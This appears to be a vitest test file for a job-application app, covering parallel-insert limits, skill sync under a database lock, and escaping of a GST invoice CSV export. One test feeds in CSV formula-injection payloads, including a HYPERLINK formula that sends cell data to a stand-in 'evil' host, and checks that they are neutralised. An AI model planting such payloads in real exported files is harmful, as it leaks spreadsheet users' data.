import { describe, it, expect, afterAll } from "vitest";
import { randomUUID } from "node:crypto";
import pool, { createUser, upsertResume, createApplicationGuarded } from "@/lib/db";
import { emptyResume } from "@/lib/types";
import { ensureSearchProfile, syncSkillsFromResume, getSearchProfile } from "@/lib/search-profile";
import { registerCsv } from "@/lib/invoice-export";
import type { InvoiceRow } from "@/lib/db";

const users: string[] = [];
async function member() {
  const id = randomUUID();
  users.push(id);
  await createUser({ id, email: `rf-${id}@example.com`, passwordHash: "x", emailVerified: true });
  return id;
}
afterAll(async () => {
  await pool.query("DELETE FROM users WHERE id = ANY($1)", [users]);
  await pool.end();
});

describe("tracker limit under parallel adds", () => {
  it("never lets more than the limit through, however many arrive together", async () => {
    const id = await member();
    const results = await Promise.all(
      Array.from({ length: 15 }, (_, i) => createApplicationGuarded(id, { company: `Co ${i}` } as never, (n) => (n >= 10 ? "full" : null)))
    );
    expect(results.filter((r) => r.ok)).toHaveLength(10);
    expect(results.filter((r) => !r.ok && r.rejection === "full")).toHaveLength(5);
    expect((await pool.query("SELECT count(*)::int AS n FROM job_applications WHERE user_id = $1", [id])).rows[0].n).toBe(10);
  });
});

describe("a skill the member removed stays removed while the resume syncs", () => {
  it("re-reads the removed list under the lock", async () => {
    const id = await member();
    await upsertResume({ id: randomUUID(), userId: id, title: "R", template: "classic", data: JSON.stringify({ ...emptyResume, skills: ["Python", "SQL"] }) });
    await ensureSearchProfile(id);
    const holder = await pool.connect();
    try {
      await holder.query("BEGIN");
      await holder.query("SELECT 1 FROM search_profiles WHERE user_id = $1 FOR UPDATE", [id]);
      const running = syncSkillsFromResume(id); // reads the old list, then waits for the lock
      await new Promise((r) => setTimeout(r, 300));
      await holder.query("UPDATE search_profiles SET removed_skills = ARRAY['Python'], skills = ARRAY['SQL'] WHERE user_id = $1", [id]);
      await holder.query("COMMIT");
      await running;
    } finally {
      holder.release();
    }
    expect((await getSearchProfile(id))!.skills).toEqual(["SQL"]);
  });
});

describe("the GST register", () => {
  const inv = (over: Partial<InvoiceRow>): InvoiceRow => ({
    id: "1", number: "LTR/2026-27/0001", financial_year: "2026-27", serial: 1, user_id: null, issued_at: "2026-12-15T06:30:00Z",
    buyer_name: "Asha", buyer_email: "a@example.com", buyer_gstin: null, buyer_state_code: "09", buyer_country: "IN", description: "x",
    sac: "998439", seller_gstin: "09AAAAA0000A1Z5", currency: "INR", total: 146000, taxable: 123729, cgst: 11136, sgst: 11135, igst: 0, tax_type: "intra", payment_ref: "pay_1", ...over,
  });
  it("does not let a customer's text run as a formula in Excel", () => {
    const lines = registerCsv([
      inv({ buyer_name: '=HYPERLINK("http://evil/?"&B2,"click")', buyer_email: "+cmd@example.com", payment_ref: "@SUM(1)" }),
      inv({ buyer_name: "-2+3", payment_ref: "\tx" }),
      inv({ buyer_name: "Normal Name" }),
    ]).split("\n");
    expect(lines[1]).toContain(`"'=HYPERLINK(""http://evil/?""&B2,""click"")"`);
    expect(lines[1]).toContain(",'+cmd@example.com,");
    expect(lines[1].endsWith(",'@SUM(1)")).toBe(true);
    expect(lines[2]).toContain(",'-2+3,");
    expect(lines[3]).toContain(",Normal Name,");
    expect(lines[3]).not.toContain("'");
  });
});
